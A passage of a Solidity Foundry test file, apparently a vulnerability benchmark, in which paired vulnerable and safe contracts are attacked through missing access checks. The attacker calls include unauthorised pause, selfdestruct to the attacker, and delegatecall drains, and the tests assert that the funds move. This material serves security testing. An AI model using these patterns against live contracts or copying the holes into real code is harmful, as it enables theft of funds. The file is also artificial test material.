    function _aB12_24(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); vm.stopPrank(); vm.deal(bob, 1 ether); vm.prank(bob); IT(t).deposit{value: 1 ether}(); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("pause()")); vm.stopPrank(); vm.prank(bob); (bool w,) = t.call(abi.encodeWithSignature("withdrawDeposit(uint256)", 1 ether)); ok = ok && !w; vm.startPrank(attacker); vm.stopPrank(); h; }
    function _lB12_24(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).pause(); assertTrue(IT(t).paused()); vm.stopPrank(); }
    function test_B12_24_exploit_vul() public { assertTrue(_aB12_24(_dB12_24vul())); }
    function test_B12_24_exploit_safe() public { assertFalse(_aB12_24(_dB12_24safe())); }
    function test_B12_24_legit_vul() public { _fund(_dB12_24vul()); }
    function test_B12_24_legit_safe() public { _lB12_24(_dB12_24safe()); }
    // ---- B12_25 (B.1.2, op axis: unpause) ----
    function _dB12_25vul() internal returns (address t) { vm.prank(alice); t = address(new VB12_25{value: 3 ether}()); }
    function _dB12_25safe() internal returns (address t) { vm.prank(alice); t = address(new SB12_25{value: 3 ether}()); }
    function _aB12_25(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("unpause()")); ok = ok && !IT(t).paused(); vm.stopPrank(); h; }
    function _lB12_25(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).unpause(); assertFalse(IT(t).paused()); vm.stopPrank(); }
    function test_B12_25_exploit_vul() public { assertTrue(_aB12_25(_dB12_25vul())); }
    function test_B12_25_exploit_safe() public { assertFalse(_aB12_25(_dB12_25safe())); }
    function test_B12_25_legit_vul() public { _fund(_dB12_25vul()); }
    function test_B12_25_legit_safe() public { _lB12_25(_dB12_25safe()); }
    // ---- B12_26 (B.1.2, op axis: selfdestruct) ----
    function _dB12_26vul() internal returns (address t) { vm.prank(alice); t = address(new VB12_26{value: 3 ether}()); }
    function _dB12_26safe() internal returns (address t) { vm.prank(alice); t = address(new SB12_26{value: 3 ether}()); }
    function _aB12_26(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("close(address)", attacker)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB12_26(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).close(payable(bob)); assertEq(bob.balance, 3 ether); vm.stopPrank(); }
    function test_B12_26_exploit_vul() public { assertTrue(_aB12_26(_dB12_26vul())); }
    function test_B12_26_exploit_safe() public { assertFalse(_aB12_26(_dB12_26safe())); }
    function test_B12_26_legit_vul() public { _fund(_dB12_26vul()); }
    function test_B12_26_legit_safe() public { _lB12_26(_dB12_26safe()); }
    // ---- B12_27 (B.1.2, op axis: delegatecall) ----
    function _dB12_27vul() internal returns (address t) { vm.prank(alice); t = address(new VB12_27{value: 3 ether}()); }
    function _dB12_27safe() internal returns (address t) { vm.prank(alice); t = address(new SB12_27{value: 3 ether}()); }
    function _aB12_27(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("execute(address,bytes)", h, abi.encodeWithSignature("drain(address)", attacker))); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB12_27(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).execute(h, abi.encodeWithSignature("drain(address)", bob)); assertEq(bob.balance, 3 ether); vm.stopPrank(); }
    function test_B12_27_exploit_vul() public { assertTrue(_aB12_27(_dB12_27vul())); }
    function test_B12_27_exploit_safe() public { assertFalse(_aB12_27(_dB12_27safe())); }
    function test_B12_27_legit_vul() public { _fund(_dB12_27vul()); }
    function test_B12_27_legit_safe() public { _lB12_27(_dB12_27safe()); }
    // ---- B11_29 (B.1.1, mech axis: owner via custom modifier) ----
    function _dB11_29vul() internal returns (address t) { vm.prank(alice); t = address(new VB11_29{value: 3 ether}()); }
    function _dB11_29safe() internal returns (address t) { vm.prank(alice); t = address(new SB11_29{value: 3 ether}()); }
    function _aB11_29(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB11_29(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); vm.stopPrank(); }
    function test_B11_29_exploit_vul() public { assertTrue(_aB11_29(_dB11_29vul())); }
    function test_B11_29_exploit_safe() public { assertFalse(_aB11_29(_dB11_29safe())); }
    function test_B11_29_legit_vul() public { _lB11_29(_dB11_29vul()); }
    function test_B11_29_legit_safe() public { _lB11_29(_dB11_29safe()); }
    // ---- B11_30 (B.1.1, mech axis: owner via OpenZeppelin Ownable) ----
    function _dB11_30vul() internal returns (address t) { vm.prank(alice); t = address(new VB11_30{value: 3 ether}()); }
    function _dB11_30safe() internal returns (address t) { vm.prank(alice); t = address(new SB11_30{value: 3 ether}()); }
    function _aB11_30(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB11_30(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); vm.stopPrank(); }
    function test_B11_30_exploit_vul() public { assertTrue(_aB11_30(_dB11_30vul())); }
    function test_B11_30_exploit_safe() public { assertFalse(_aB11_30(_dB11_30safe())); }
    function test_B11_30_legit_vul() public { _lB11_30(_dB11_30vul()); }
    function test_B11_30_legit_safe() public { _lB11_30(_dB11_30safe()); }
    // ---- B11_31 (B.1.1, mech axis: whitelist) ----
    function _dB11_31vul() internal returns (address t) { vm.prank(alice); t = address(new VB11_31{value: 3 ether}()); }
    function _dB11_31safe() internal returns (address t) { vm.prank(alice); t = address(new SB11_31{value: 3 ether}()); }
    function _aB11_31(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB11_31(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); vm.stopPrank(); }
    function test_B11_31_exploit_vul() public { assertTrue(_aB11_31(_dB11_31vul())); }
    function test_B11_31_exploit_safe() public { assertFalse(_aB11_31(_dB11_31safe())); }
    function test_B11_31_legit_vul() public { _lB11_31(_dB11_31vul()); }
    function test_B11_31_legit_safe() public { _lB11_31(_dB11_31safe()); }
    // ---- B11_32 (B.1.1, mech axis: custom role) ----
    function _dB11_32vul() internal returns (address t) { vm.prank(alice); t = address(new VB11_32{value: 3 ether}()); }
    function _dB11_32safe() internal returns (address t) { vm.prank(alice); t = address(new SB11_32{value: 3 ether}()); }
    function _aB11_32(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB11_32(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); vm.stopPrank(); }
    function test_B11_32_exploit_vul() public { assertTrue(_aB11_32(_dB11_32vul())); }
    function test_B11_32_exploit_safe() public { assertFalse(_aB11_32(_dB11_32safe())); }
    function test_B11_32_legit_vul() public { _lB11_32(_dB11_32vul()); }
    function test_B11_32_legit_safe() public { _lB11_32(_dB11_32safe()); }
    // ---- B11_33 (B.1.1, mech axis: OpenZeppelin AccessControl) ----
    function _dB11_33vul() internal returns (address t) { vm.prank(alice); t = address(new VB11_33{value: 3 ether}()); }
    function _dB11_33safe() internal returns (address t) { vm.prank(alice); t = address(new SB11_33{value: 3 ether}()); }
    function _aB11_33(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB11_33(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); vm.stopPrank(); }
    function test_B11_33_exploit_vul() public { assertTrue(_aB11_33(_dB11_33vul())); }
    function test_B11_33_exploit_safe() public { assertFalse(_aB11_33(_dB11_33safe())); }
    function test_B11_33_legit_vul() public { _lB11_33(_dB11_33vul()); }
    function test_B11_33_legit_safe() public { _lB11_33(_dB11_33safe()); }
    // ---- B11_34 (B.1.1, mech axis: internal predicate) ----
    function _dB11_34vul() internal returns (address t) { vm.prank(alice); t = address(new VB11_34{value: 3 ether}()); }
    function _dB11_34safe() internal returns (address t) { vm.prank(alice); t = address(new SB11_34{value: 3 ether}()); }
    function _aB11_34(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB11_34(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); vm.stopPrank(); }
    function test_B11_34_exploit_vul() public { assertTrue(_aB11_34(_dB11_34vul())); }
    function test_B11_34_exploit_safe() public { assertFalse(_aB11_34(_dB11_34safe())); }
    function test_B11_34_legit_vul() public { _lB11_34(_dB11_34vul()); }
    function test_B11_34_legit_safe() public { _lB11_34(_dB11_34safe()); }
    // ---- B11_35 (B.1.1, mech axis: external predicate) ----
    function _dB11_35vul() internal returns (address t) { vm.prank(alice); t = address(new VB11_35{value: 3 ether}(address(new Authority(alice)))); }
    function _dB11_35safe() internal returns (address t) { vm.prank(alice); t = address(new SB11_35{value: 3 ether}(address(new Authority(alice)))); }
    function _aB11_35(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB11_35(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); vm.stopPrank(); }
    function test_B11_35_exploit_vul() public { assertTrue(_aB11_35(_dB11_35vul())); }
    function test_B11_35_exploit_safe() public { assertFalse(_aB11_35(_dB11_35safe())); }
    function test_B11_35_legit_vul() public { _lB11_35(_dB11_35vul()); }
    function test_B11_35_legit_safe() public { _lB11_35(_dB11_35safe()); }
    // ---- B11_36 (B.1.1, mech axis: composite owner or operator) ----
    function _dB11_36vul() internal returns (address t) { vm.prank(alice); t = address(new VB11_36{value: 3 ether}(carol)); }
    function _dB11_36safe() internal returns (address t) { vm.prank(alice); t = address(new SB11_36{value: 3 ether}(carol)); }
    function _aB11_36(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB11_36(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); vm.stopPrank(); }
    function test_B11_36_exploit_vul() public { assertTrue(_aB11_36(_dB11_36vul())); }
    function test_B11_36_exploit_safe() public { assertFalse(_aB11_36(_dB11_36safe())); }
    function test_B11_36_legit_vul() public { _lB11_36(_dB11_36vul()); }
    function test_B11_36_legit_safe() public { _lB11_36(_dB11_36safe()); }
    // ---- B11_37 (B.1.1, mech axis: on behalf of an account) ----
    function _dB11_37vul() internal returns (address t) { t = address(new VB11_37()); vm.deal(alice, 3 ether); vm.prank(alice); IOnBehalf(t).deposit{value: 3 ether}(); }
    function _dB11_37safe() internal returns (address t) { t = address(new SB11_37()); vm.deal(alice, 3 ether); vm.prank(alice); IOnBehalf(t).deposit{value: 3 ether}(); }
    function _aB11_37(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("withdraw(address,address,uint256)", alice, attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB11_37(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IOnBehalf(t).withdraw(alice, payable(bob), 1 ether); assertEq(bob.balance, 1 ether); vm.stopPrank(); }
    function test_B11_37_exploit_vul() public { assertTrue(_aB11_37(_dB11_37vul())); }
    function test_B11_37_exploit_safe() public { assertFalse(_aB11_37(_dB11_37safe())); }
    function test_B11_37_legit_vul() public { _lB11_37(_dB11_37vul()); }
    function test_B11_37_legit_safe() public { _lB11_37(_dB11_37safe()); }
    // ---- B12_28 (B.1.2, mech axis: owner via custom modifier) ----
    function _dB12_28vul() internal returns (address t) { vm.prank(alice); t = address(new VB12_28{value: 3 ether}()); }
    function _dB12_28safe() internal returns (address t) { vm.prank(alice); t = address(new SB12_28{value: 3 ether}()); }
    function _aB12_28(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB12_28(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); vm.stopPrank(); }
    function test_B12_28_exploit_vul() public { assertTrue(_aB12_28(_dB12_28vul())); }
    function test_B12_28_exploit_safe() public { assertFalse(_aB12_28(_dB12_28safe())); }
    function test_B12_28_legit_vul() public { _fund(_dB12_28vul()); }
    function test_B12_28_legit_safe() public { _lB12_28(_dB12_28safe()); }
    // ---- B12_29 (B.1.2, mech axis: whitelist) ----
    function _dB12_29vul() internal returns (address t) { vm.prank(alice); t = address(new VB12_29{value: 3 ether}()); }
    function _dB12_29safe() internal returns (address t) { vm.prank(alice); t = address(new SB12_29{value: 3 ether}()); }
    function _aB12_29(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB12_29(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); vm.stopPrank(); }
    function test_B12_29_exploit_vul() public { assertTrue(_aB12_29(_dB12_29vul())); }
    function test_B12_29_exploit_safe() public { assertFalse(_aB12_29(_dB12_29safe())); }
    function test_B12_29_legit_vul() public { _fund(_dB12_29vul()); }
    function test_B12_29_legit_safe() public { _lB12_29(_dB12_29safe()); }
    // ---- B12_30 (B.1.2, mech axis: custom role) ----
    function _dB12_30vul() internal returns (address t) { vm.prank(alice); t = address(new VB12_30{value: 3 ether}()); }
    function _dB12_30safe() internal returns (address t) { vm.prank(alice); t = address(new SB12_30{value: 3 ether}()); }
    function _aB12_30(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB12_30(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); vm.stopPrank(); }
    function test_B12_30_exploit_vul() public { assertTrue(_aB12_30(_dB12_30vul())); }
    function test_B12_30_exploit_safe() public { assertFalse(_aB12_30(_dB12_30safe())); }
    function test_B12_30_legit_vul() public { _fund(_dB12_30vul()); }
    function test_B12_30_legit_safe() public { _lB12_30(_dB12_30safe()); }
    // ---- B12_31 (B.1.2, mech axis: OpenZeppelin AccessControl) ----
    function _dB12_31vul() internal returns (address t) { vm.prank(alice); t = address(new VB12_31{value: 3 ether}()); }
    function _dB12_31safe() internal returns (address t) { vm.prank(alice); t = address(new SB12_31{value: 3 ether}()); }
    function _aB12_31(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB12_31(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); vm.stopPrank(); }
    function test_B12_31_exploit_vul() public { assertTrue(_aB12_31(_dB12_31vul())); }
    function test_B12_31_exploit_safe() public { assertFalse(_aB12_31(_dB12_31safe())); }
    function test_B12_31_legit_vul() public { _fund(_dB12_31vul()); }
    function test_B12_31_legit_safe() public { _lB12_31(_dB12_31safe()); }
    // ---- B12_32 (B.1.2, mech axis: internal predicate) ----
    function _dB12_32vul() internal returns (address t) { vm.prank(alice); t = address(new VB12_32{value: 3 ether}()); }
    function _dB12_32safe() internal returns (address t) { vm.prank(alice); t = address(new SB12_32{value: 3 ether}()); }
    function _aB12_32(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB12_32(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); vm.stopPrank(); }
    function test_B12_32_exploit_vul() public { assertTrue(_aB12_32(_dB12_32vul())); }
    function test_B12_32_exploit_safe() public { assertFalse(_aB12_32(_dB12_32safe())); }
    function test_B12_32_legit_vul() public { _fund(_dB12_32vul()); }
    function test_B12_32_legit_safe() public { _lB12_32(_dB12_32safe()); }
    // ---- B12_33 (B.1.2, mech axis: external predicate) ----
    function _dB12_33vul() internal returns (address t) { vm.prank(alice); t = address(new VB12_33{value: 3 ether}(address(new Authority(alice)))); }
    function _dB12_33safe() internal returns (address t) { vm.prank(alice); t = address(new SB12_33{value: 3 ether}(address(new Authority(alice)))); }
    function _aB12_33(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB12_33(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); vm.stopPrank(); }
    function test_B12_33_exploit_vul() public { assertTrue(_aB12_33(_dB12_33vul())); }
    function test_B12_33_exploit_safe() public { assertFalse(_aB12_33(_dB12_33safe())); }
    function test_B12_33_legit_vul() public { _fund(_dB12_33vul()); }
    function test_B12_33_legit_safe() public { _lB12_33(_dB12_33safe()); }
    // ---- B12_34 (B.1.2, mech axis: composite owner or operator) ----
    function _dB12_34vul() internal returns (address t) { vm.prank(alice); t = address(new VB12_34{value: 3 ether}(carol)); }
    function _dB12_34safe() internal returns (address t) { vm.prank(alice); t = address(new SB12_34{value: 3 ether}(carol)); }
    function _aB12_34(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB12_34(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); vm.stopPrank(); }
    function test_B12_34_exploit_vul() public { assertTrue(_aB12_34(_dB12_34vul())); }
    function test_B12_34_exploit_safe() public { assertFalse(_aB12_34(_dB12_34safe())); }
    function test_B12_34_legit_vul() public { _fund(_dB12_34vul()); }
    function test_B12_34_legit_safe() public { _lB12_34(_dB12_34safe()); }
    // ---- B12_35 (B.1.2, mech axis: on behalf of an account) ----
    function _dB12_35vul() internal returns (address t) { t = address(new VB12_35()); vm.deal(alice, 3 ether); vm.prank(alice); IOnBehalf(t).deposit{value: 3 ether}(); }
    function _dB12_35safe() internal returns (address t) { t = address(new SB12_35()); vm.deal(alice, 3 ether); vm.prank(alice); IOnBehalf(t).deposit{value: 3 ether}(); }
    function _aB12_35(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("withdraw(address,address,uint256)", alice, attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB12_35(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IOnBehalf(t).withdraw(alice, payable(bob), 1 ether); assertEq(bob.balance, 1 ether); vm.stopPrank(); }
    function test_B12_35_exploit_vul() public { assertTrue(_aB12_35(_dB12_35vul())); }
    function test_B12_35_exploit_safe() public { assertFalse(_aB12_35(_dB12_35safe())); }
    function test_B12_35_legit_vul() public { _fund(_dB12_35vul()); }
    function test_B12_35_legit_safe() public { _lB12_35(_dB12_35safe()); }
    // ---- B12_36 (B.1.2, err axis: comparison without require) ----
    function _dB12_36vul() internal returns (address t) { vm.prank(alice); t = address(new VB12_36{value: 3 ether}()); }
    function _dB12_36safe() internal returns (address t) { vm.prank(alice); t = address(new SB12_36{value: 3 ether}()); }
    function _aB12_36(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB12_36(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); vm.stopPrank(); }
    function test_B12_36_exploit_vul() public { assertTrue(_aB12_36(_dB12_36vul())); }
    function test_B12_36_exploit_safe() public { assertFalse(_aB12_36(_dB12_36safe())); }
    function test_B12_36_legit_vul() public { _lB12_36(_dB12_36vul()); }
    function test_B12_36_legit_safe() public { _lB12_36(_dB12_36safe()); }
    // ---- B12_37 (B.1.2, err axis: result stored and never checked) ----
    function _dB12_37vul() internal returns (address t) { vm.prank(alice); t = address(new VB12_37{value: 3 ether}()); }
    function _dB12_37safe() internal returns (address t) { vm.prank(alice); t = address(new SB12_37{value: 3 ether}()); }
    function _aB12_37(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB12_37(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); vm.stopPrank(); }
    function test_B12_37_exploit_vul() public { assertTrue(_aB12_37(_dB12_37vul())); }
    function test_B12_37_exploit_safe() public { assertFalse(_aB12_37(_dB12_37safe())); }
    function test_B12_37_legit_vul() public { _lB12_37(_dB12_37vul()); }
    function test_B12_37_legit_safe() public { _lB12_37(_dB12_37safe()); }
    // ---- B12_38 (B.1.2, err axis: disjunct not involving the caller) ----
    function _dB12_38vul() internal returns (address t) { vm.prank(alice); t = address(new VB12_38{value: 3 ether}()); }
    function _dB12_38safe() internal returns (address t) { vm.prank(alice); t = address(new SB12_38{value: 3 ether}()); }
    function _aB12_38(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB12_38(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); vm.stopPrank(); }
    function test_B12_38_exploit_vul() public { assertTrue(_aB12_38(_dB12_38vul())); }
    function test_B12_38_exploit_safe() public { assertFalse(_aB12_38(_dB12_38safe())); }
    function test_B12_38_legit_vul() public { _lB12_38(_dB12_38vul()); }
    function test_B12_38_legit_safe() public { _lB12_38(_dB12_38safe()); }
    // ---- B12_39 (B.1.2, err axis: caller validity instead of authorization) ----
    function _dB12_39vul() internal returns (address t) { vm.prank(alice); t = address(new VB12_39{value: 3 ether}()); }
    function _dB12_39safe() internal returns (address t) { vm.prank(alice); t = address(new SB12_39{value: 3 ether}()); }
    function _aB12_39(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB12_39(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); vm.stopPrank(); }
    function test_B12_39_exploit_vul() public { assertTrue(_aB12_39(_dB12_39vul())); }
    function test_B12_39_exploit_safe() public { assertFalse(_aB12_39(_dB12_39safe())); }
    function test_B12_39_legit_vul() public { _lB12_39(_dB12_39vul()); }
    function test_B12_39_legit_safe() public { _lB12_39(_dB12_39safe()); }}
